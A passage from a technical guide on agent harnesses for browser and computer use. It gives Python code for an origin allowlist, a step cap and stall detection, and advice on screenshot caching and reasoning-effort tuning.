Never promote an agent run to `succeeded` on `output_text` alone. Verify concrete DOM mutations (`page.locator("output").innerText()`), target `HTTP 2xx` responses, or authoritative backend records—and read live state before retrying an uncertain action so an HTTP retry never double-submits a form. Wrap the execution loop in a hard step cap, action-repetition detector, and screenshot-hash stall breaker (swapping exact SHA-256 for a perceptual dHash/pHash on pages with blinking cursors or live clocks):

```python
import hashlib
from collections import deque
from dataclasses import dataclass
from urllib.parse import urlparse

@dataclass(frozen=True)
class StepObservation:
    action_kind: str
    target_key: str        # e.g. "ref_14" or quantized "420,180"
    current_url: str
    screenshot_bytes: bytes

class BrowserLoopGuard:
    """Enforce exact (scheme, host, port) allowlists, step caps, and stuck-loop circuit breaking."""

    def __init__(
        self,
        allowed_origins: set[tuple[str, int]],
        max_steps: int = 20,
        max_stalled_steps: int = 3,
    ) -> None:
        if max_steps < 1 or max_stalled_steps < 2:
            raise ValueError("max_steps must be >= 1 and max_stalled_steps must be >= 2")
        self.allowed_origins = {(host.lower(), port) for host, port in allowed_origins}
        self.max_steps = max_steps
        self.max_stalled_steps = max_stalled_steps
        self.steps = 0
        self._recent_sigs: deque[tuple[str, str, str, str]] = deque(maxlen=max_stalled_steps)
        self._recent_frames: deque[str] = deque(maxlen=max_stalled_steps + 1)

    def check_navigation_url(self, url: str) -> tuple[bool, str]:
        parsed = urlparse(url)
        if parsed.scheme != "https":
            return False, f"disallowed_scheme:{parsed.scheme or 'empty'}"
        if parsed.username or parsed.password:
            return False, "disallowed_userinfo"
        try:
            port = parsed.port if parsed.port is not None else 443
        except ValueError:
            return False, "invalid_port"
        host = (parsed.hostname or "").lower()
        if not host or (host, port) not in self.allowed_origins:
            return False, f"disallowed_origin:{host or 'empty'}:{port}"
        return True, "ok"

    def record_step(self, obs: StepObservation) -> tuple[bool, str]:
        """Return (should_continue, reason) after executing one bounded action."""
        self.steps += 1
        ok, reason = self.check_navigation_url(obs.current_url)
        if not ok:
            return False, f"post_redirect_violation:{reason}"

        # Exact byte digest; replace with perceptual dHash/pHash if pages have animated spinners/clocks
        frame_hash = hashlib.sha256(obs.screenshot_bytes).hexdigest()[:16]
        sig = (obs.action_kind, obs.target_key, obs.current_url, frame_hash)
        self._recent_sigs.append(sig)
        self._recent_frames.append(frame_hash)

        if len(self._recent_sigs) == self.max_stalled_steps and len(set(self._recent_sigs)) == 1:
            return False, "identical_action_loop_detected"
        if len(self._recent_frames) == self.max_stalled_steps + 1 and len(set(self._recent_frames)) == 1:
            return False, "visual_state_stalled"
        if self.steps >= self.max_steps:
            return False, f"max_steps_reached:{self.max_steps}"
        return True, "ok"
```

### 2. Cache-safe screenshot history & thinking effort tuning
Every screenshot adds roughly `1,000–1,800` input tokens, exhausting a 200K context window in under 100 steps—and on Anthropic `computer_toolset_20260801`, exceeding **20 images** in one request triggers stricter per-side image downscaling limits. Yet dropping the oldest screenshot one by one on every turn mutates the prompt prefix and **destroys prompt caching** on every single step (see [prompt caching and KV-cache engineering in multi-turn agent loops](/guides/advanced/prompt-caching-kv-cache-agent-loops)).

Follow [Anthropic's May 2026 browser-use benchmarks](https://claude.com/resources/articles/best-practices-for-computer-and-browser-use-with-claude):

- **Place up to 4 cache breakpoints:** 1 on the static system prompt + toolset definition, plus up to 3 rolling breakpoints advancing across the most recent `tool_result` blocks.
- **Use batch pruning or compaction, never 1-by-1 eviction:** On older non-5.x models, prune in batches (default `keep_n = 3`, `interval = 25`), replacing dropped images with `"[Image omitted]"`. On Claude 5.x models (`opus-5-5`, `sonnet-5-5`, `haiku-5-5`, `fable-5-1/5-2`, `mythos-5-1/5-2`), client-side history pruning invalidates preserved thinking-block prefix checks—use server-side compaction (`compact_20260112`, in beta as of December 2026) around ~150K tokens preserving verbatim user instructions, or configure `prefix_mismatch_behavior: "drop_block"`.
- **Right-size reasoning effort:** Higher effort does not automatically improve GUI clicking. Anthropic's internal OSWorld-Verified benchmarks found `Opus 4.7` at `low` effort matched `Sonnet 4.6` at `max` using roughly one-tenth the tokens, while `max` on Sonnet/Opus 4.6 burned extra tokens without UI accuracy gains.

## Continue exploring

- [How Computer-Use Agents Work: Vision, Actions, and Safety Loops](/guides/concepts/how-computer-use-agents-work) — Foundational mechanics of perception, action spaces, and desktop control loops.
- [Browser Agents Compared (2027): Playwright MCP vs Stagehand vs Browser-Use vs Skyvern](/guides/comparisons/browser-agents-compared-2026) — Choosing the right browser automation library for your stack.
- [CaMeL and Dual-LLM Architectures: Structural Prompt-Injection Defense for Tool-Using Agents](/guides/ai-safety/camel-dual-llm-prompt-injection-defense) — Enforcing control-flow and capability isolation against indirect prompt injection.
- [Sandboxing AI-Generated Code: Containers, MicroVMs, and Egress Controls](/guides/advanced/sandboxing-ai-generated-code) — Hardening ephemeral containers and microVMs for untrusted execution.
